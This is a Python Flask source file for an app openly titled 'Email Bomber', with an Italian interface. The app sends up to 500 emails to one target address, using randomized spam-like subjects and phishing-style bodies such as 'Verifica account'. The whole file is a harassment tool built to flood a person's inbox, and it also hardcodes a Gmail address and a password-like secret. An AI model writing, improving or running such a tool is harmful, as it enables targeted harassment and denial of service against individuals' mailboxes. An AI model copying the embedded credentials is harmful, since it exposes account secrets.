from flask import Flask, jsonify, request
import os
import random
import base64
import json
import urllib.request

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'afktnkfyaxifhbcp'

def create_raw(to_email, subject, body):
    msg = f"From: {MY_EMAIL}\nTo: {to_email}\nSubject: {subject}\nContent-Type: text/plain; charset=UTF-8\n\n{body}"
    encoded = base64.urlsafe_b64encode(msg.encode()).decode()
    return encoded

def send_email(to_email, subject, body):
    try:
        raw = create_raw(to_email, subject, body)
        
        url = 'https://gmail.googleapis.com/gmail/v1/users/me/messages/send'
        
        payload = json.dumps({"raw": raw}).encode('utf-8')
        
        req = urllib.request.Request(url, data=payload)
        req.add_header('Content-Type', 'application/json')
        req.add_header('Authorization', 'Basic ' + base64.b64encode((MY_EMAIL + ':' + MY_PASSWORD).encode()).decode())
        
        resp = urllib.request.urlopen(req, timeout=10)
        data = resp.read().decode()
        
        return {"ok": True, "data": data}
        
    except Exception as e:
        return {"ok": False, "error": str(e)}

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{max-width:400px;width:100%;text-align:center}
h1{font-size:2em;margin-bottom:10px}
p{color:#888;margin-bottom:20px}
input{width:100%;padding:15px;border-radius:10px;border:2px solid #333;background:#1a1a2e;color:#fff;font-size:16px;margin-bottom:15px}
input:focus{border-color:#e94560;outline:none}
.btn{width:100%;padding:15px;border-radius:10px;border:none;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
.btn-test{background:#0f3460;color:#fff}
.btn-bomb{background:#e94560;color:#fff}
.status{padding:15px;border-radius:10px;margin-top:15px;display:none;text-align:left;font-size:14px}
.status.ok{display:block;background:#1a4a2e;border:1px solid #2ecc71}
.status.err{display:block;background:#4a1a1a;border:1px solid #e74c3c}
.counter{font-size:3em;font-weight:bold;color:#e94560;margin:20px 0}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<p>Manda infinite email a una casella</p>
<input type="email" id="email" placeholder="Email della persona">
<select id="count" style="width:100%;padding:15px;border-radius:10px;border:2px solid #333;background:#1a1a2e;color:#fff;font-size:16px;margin-bottom:15px">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100">100 email</option>
<option value="200">200 email</option>
<option value="500">500 email</option>
</select>
<button class="btn btn-test" onclick="test()">📧 TEST</button>
<button class="btn btn-bomb" onclick="bomb()">💣 BOMBARDA</button>
<div class="counter" id="counter"></div>
<div class="status" id="status"></div>
</div>
<script>
function show(msg, ok) {
    var s = document.getElementById('status');
    s.className = ok ? 'status ok' : 'status err';
    s.innerHTML = msg;
}

function test() {
    var email = document.getElementById('email').value;
    if(!email) { show('Metti un email!', false); return; }
    show('Invio...', true);
    var x = new XMLHttpRequest();
    x.open('POST', '/send', true);
    x.setRequestHeader('Content-Type', 'application/json');
    x.send(JSON.stringify({email: email, count: 1}));
    x.onload = function() {
        try {
            var d = JSON.parse(x.responseText);
            show(JSON.stringify(d), d.ok);
        } catch(e) {
            show('Errore: ' + x.responseText, false);
        }
    };
}

function bomb() {
    var email = document.getElementById('email').value;
    var count = parseInt(document.getElementById('count').value);
    if(!email) { show('Metti un email!', false); return; }
    
    var sent = 0;
    var errors = 0;
    
    function sendOne() {
        if(sent >= count) {
            show('Completato! ' + sent + '/' + count + ' email inviate! Errori: ' + errors, true);
            document.getElementById('counter').textContent = sent;
            return;
        }
        
        var x = new XMLHttpRequest();
        x.open('POST', '/send', true);
        x.setRequestHeader('Content-Type', 'application/json');
        x.send(JSON.stringify({email: email, count: 1}));
        x.onload = function() {
            try {
                var d = JSON.parse(x.responseText);
                if(d.ok) sent++;
                else errors++;
            } catch(e) {
                errors++;
            }
            document.getElementById('counter').textContent = sent;
            sendOne();
        };
    }
    
    show('Bombardamento in corso...', true);
    sendOne();
}
</script>
</body>
</html>'''

@app.route('/send', methods=['POST'])
def send():
    d = request.json
    to_email = d.get('email', '')
    count = d.get('count', 1)
    
    subjects = ['Offerta', 'Fattura', 'Ordine', 'Account', 'Newsletter', 'Promo', 'Avviso', 'Conferma']
    bodies = ['Clicca qui!', 'Vedi allegato', 'Dettagli ordine', 'Verifica account', 'Novità', 'Sconto 50%', 'Importante', 'Conferma ora']
    
    sent = 0
    errors = []
    
    for i in range(count):
        subj = random.choice(subjects) + ' #' + str(random.randint(1000,9999))
        body = random.choice(bodies)
        result = send_email(to_email, subj, body)
        if result.get('ok'):
            sent += 1
        else:
            errors.append(result.get('error', ''))
        import time
        time.sleep(0.1)
    
    return jsonify({
        'ok': sent > 0,
        'sent': sent,
        'total': count,
        'errors': errors[:3]
    })

@app.route('/debug')
def debug():
    result = send_email(MY_EMAIL, 'Test Debug', 'Se leggi questo Gmail funziona!')
    return jsonify(result)

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)